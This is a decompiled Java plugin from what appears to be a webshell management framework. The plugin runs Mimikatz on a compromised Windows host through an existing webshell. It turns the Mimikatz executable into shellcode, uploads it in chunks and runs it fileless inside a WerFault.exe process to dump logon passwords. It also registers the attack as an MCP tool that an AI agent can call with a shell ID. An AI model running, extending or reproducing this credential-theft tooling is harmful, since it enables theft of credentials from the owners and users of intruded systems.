//
// Source code recreated from a .class file by IntelliJ IDEA
// (powered by FernFlower decompiler)
//

package shells.plugins.generic;

import core.EasyI18N;
import core.Encoding;
import core.imp.Payload;
import core.imp.Plugin;
import core.shell.ShellEntity;
import core.ui.component.RTextArea;
import core.ui.component.dialog.GOptionPane;
import java.awt.BorderLayout;
import java.awt.event.ActionEvent;
import java.awt.event.ComponentAdapter;
import java.awt.event.ComponentEvent;
import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.io.PrintStream;
import java.io.PrintWriter;
import java.io.StringWriter;
import java.util.Map;
import javax.swing.JButton;
import javax.swing.JLabel;
import javax.swing.JPanel;
import javax.swing.JScrollPane;
import javax.swing.JSplitPane;
import javax.swing.JTextField;
import util.UiFunction;
import util.automaticBindClick;
import util.functions;
import util.http.ReqParameter;
import core.annotation.McpTool;
import core.annotation.McpParam;

public abstract class Mimikatz implements Plugin {
    private final JPanel panel = new JPanel(new BorderLayout());
    private final JLabel argsLabel = new JLabel("args");
    private final JTextField argsTextField = new JTextField(" \"privilege::debug\" \"sekurlsa::logonpasswords\" \"exit\" ");
    private final JButton runButton = new JButton("Run");
    private final JSplitPane splitPane = new JSplitPane();
    private final RTextArea resultTextArea = new RTextArea();
    protected ShellEntity shellEntity;
    protected Payload payload;
    private Encoding encoding;
    private ShellcodeLoader loader;

    public Mimikatz() {
        this.splitPane.setOrientation(0);
        this.splitPane.setDividerSize(0);
        JPanel topPanel = new JPanel();
        topPanel.add(this.argsLabel);
        topPanel.add(this.argsTextField);
        topPanel.add(this.runButton);
        this.splitPane.setTopComponent(topPanel);
        this.splitPane.setBottomComponent(new JScrollPane(this.resultTextArea));
        this.splitPane.addComponentListener(new ComponentAdapter() {
            public void componentResized(ComponentEvent e) {
                Mimikatz.this.splitPane.setDividerLocation(0.15);
            }
        });
        this.panel.add(this.splitPane);
        EasyI18N.installObject(this);
    }

    protected abstract ShellcodeLoader getShellcodeLoader();

    protected ShellcodeLoader createLoader() {
        return null;
    }

    private byte[] readMimikatzPe() {
        String name = PayloadArch.mimikatzAssetName(this.payload);
        InputStream in = Mimikatz.class.getResourceAsStream("assets/" + name);
        if (in == null) {
            return null;
        }
        return functions.readInputStreamAutoClose(in);
    }

    private ShellcodeLoader ensureLoader() {
        if (this.loader != null) {
            return this.loader;
        }
        try {
            if (this.shellEntity != null && this.shellEntity.getFrame() != null) {
                this.loader = this.getShellcodeLoader();
            }
        } catch (Throwable ignored) {
        }
        if (this.loader == null) {
            this.loader = this.createLoader();
        }
        return this.loader;
    }

    private void runButtonClick(ActionEvent actionEvent) {
        this.loader = this.ensureLoader();
        if (this.loader == null) {
            GOptionPane.showMessageDialog(UiFunction.getParentFrame(this.panel), "loader not found");
            return;
        }
        final byte[] pe;
        try {
            pe = this.readMimikatzPe();
        } catch (Exception e) {
            GOptionPane.showMessageDialog(UiFunction.getParentFrame(this.panel), e.getMessage());
            return;
        }
        if (pe == null || pe.length == 0) {
            GOptionPane.showMessageDialog(UiFunction.getParentFrame(this.panel), "missing " + PayloadArch.mimikatzAssetName(this.payload));
            return;
        }
        final String args = this.argsTextField.getText().trim();
        final ShellcodeLoader loader = this.loader;
        this.runButton.setEnabled(false);
        // 放后台线程：提权注入后要轮询目标端日志文件，别把 EDT 卡住
        new Thread(new Runnable() {
            public void run() {
                try {
                    byte[] result = null;
                    if (loader instanceof shells.plugins.csharp.ShellcodeLoader) {
                        // 提权注入路径：宿主 stdout 不通，改用 mimikatz 的 log 落文件回收
                        result = ((shells.plugins.csharp.ShellcodeLoader) loader)
                                .runPe2CaptureMimikatzLog(args, pe, 6000);
                    }
                    if (result == null) {
                        result = loader.runPe2(args, pe, 6000);
                    }
                    final String text = Mimikatz.this.encoding.Decoding(result);
                    javax.swing.SwingUtilities.invokeLater(new Runnable() {
                        public void run() {
                            Mimikatz.this.resultTextArea.setText(text);
                        }
                    });
                } catch (final Exception e) {
                    javax.swing.SwingUtilities.invokeLater(new Runnable() {
                        public void run() {
                            GOptionPane.showMessageDialog(UiFunction.getParentFrame(Mimikatz.this.panel), e.getMessage());
                        }
                    });
                } finally {
                    javax.swing.SwingUtilities.invokeLater(new Runnable() {
                        public void run() {
                            Mimikatz.this.runButton.setEnabled(true);
                        }
                    });
                }
            }
        }, "mimikatz-run").start();
    }

    @McpTool(name = "run", desc = "Mimikatz 凭据获取 (默认: privilege::debug sekurlsa::logonpasswords exit; 免 frame 纯内存加载执行, 不落地)", params = {
            @McpParam(name = "shellId", required = true, desc = "Shell ID"),
            @McpParam(name = "command", defaultValue = "privilege::debug sekurlsa::logonpasswords exit", desc = "mimikatz 参数") })
    public String mcpRun(Map<String, Object> args) {
        String cmd = String.valueOf(args.getOrDefault("command", "privilege::debug sekurlsa::logonpasswords exit"));
        String payloadName = this.shellEntity == null ? null : this.shellEntity.getPayload();
        if (payloadName != null && payloadName.toLowerCase().contains("csharp")) {
            // C# payload 走 AsmLoader/potato 的 runPe2；原来的 Java 共享内存加载链
            // (mcpLoadJarShared + plugin.ShellcodeLoader) 只对 Java 载荷有效，
            // 在 C# 载荷上必然返回「ShellcodeLoader/JNA 加载失败」。
            try {
                return mcpRunCSharp(cmd);
            } catch (Exception e) {
                StringWriter sw = new StringWriter();
                e.printStackTrace(new PrintWriter(sw));
                return "执行失败:\n" + sw.toString();
            }
        }
        try {
            byte[] pe = this.readMimikatzPe();
            if (pe == null || pe.length == 0) {
                return "missing " + PayloadArch.mimikatzAssetName(this.payload);
            }
            // 1. 确保 ShellcodeLoader + JNA 已加载 (TH_TOOLS 免 frame 共享内存加载链)
            if (!shells.plugins.java.TH_TOOLS.mcpLoadJarShared(this.shellEntity, this.payload)) {
                return "ShellcodeLoader/JNA 加载失败";
            }
            // 2. 原生 PE -> shellcode (客户端转换)
            byte[] shellcode = PeLoader.peToShellcode(pe, new PrintStream(new ByteArrayOutputStream()));
            if (shellcode == null || shellcode.length == 0) {
                return "PE 转 shellcode 失败";
            }
            // 3. 目标端 ShellcodeLoader.run 内存执行 (宿主进程 + mimikatz 参数, 仿 runPe2 拼接)
            ReqParameter rp = new ReqParameter();
            rp.add("excuteFile", "C:\\Windows\\System32\\WerFault.exe " + cmd);
            rp.add("type", "start");
            if (shellcode.length > this.shellEntity.getOnceBigFileUploadByteNum()) {
                String memFile = "mem://" + java.util.UUID.randomUUID().toString();
                int once = this.shellEntity.getOnceBigFileUploadByteNum();
                for (int off = 0; off < shellcode.length; off += once) {
                    byte[] chunk = java.util.Arrays.copyOfRange(shellcode, off, Math.min(off + once, shellcode.length));
                    String flag = this.payload.bigFileUpload(memFile, (long) off, chunk);
                    if (!"ok".equals(flag)) return "shellcode 分片上传失败: " + flag;
                }
                rp.add("memfile", memFile);
            } else {
                rp.add("shellcode", shellcode);
            }
            rp.add("readWaitTime", "60000");
            byte[] result = this.payload.evalFunc("plugin.ShellcodeLoader", "run", rp);
            return core.Encoding.getEncoding(this.shellEntity).Decoding(result);
        } catch (Exception e) {
            StringWriter sw = new StringWriter();
            e.printStackTrace(new PrintWriter(sw));
            return "执行失败:\n" + sw.toString();
        }
    }

    /** C# payload 版：与 UI Run 按钮同一条链（memfile/提权日志回收由 csharp ShellcodeLoader 负责）。 */
    private String mcpRunCSharp(String cmd) throws Exception {
        byte[] pe = this.readMimikatzPe();
        if (pe == null || pe.length == 0) {
            return "missing " + PayloadArch.mimikatzAssetName(this.payload);
        }
        ShellcodeLoader loader = this.ensureLoader();
        if (loader == null) {
            return "创建 ShellcodeLoader 失败";
        }
        byte[] result = null;
        if (loader instanceof shells.plugins.csharp.ShellcodeLoader) {
            result = ((shells.plugins.csharp.ShellcodeLoader) loader)
                    .runPe2CaptureMimikatzLog(cmd, pe, 6000);
        }
        if (result == null) {
            result = loader.runPe2(cmd, pe, 15000);
        }
        if (result == null) {
            return "mimikatz 无响应（evalFunc 返回 null，目标端可能已回收或会话失效），请重试一次。";
        }
        String text = this.encoding == null ? new String(result) : this.encoding.Decoding(result);
        if (text == null || text.trim().isEmpty()) {
            return "mimikatz 无回显：起进程注入的宿主 stdout 接不回 HTTP。\n"
                    + "目标可用时请用 potato_tool 的「进程内反射」模式获取 dump。";
        }
        return text;
    }

    public void init(ShellEntity shellEntity) {
        this.shellEntity = shellEntity;
        this.payload = this.shellEntity.getPayloadModule();
        this.encoding = Encoding.getEncoding(this.shellEntity);
        automaticBindClick.bindJButtonClick(Mimikatz.class, this, Mimikatz.class, this);
    }

    public JPanel getView() {
        return this.panel;
    }
}
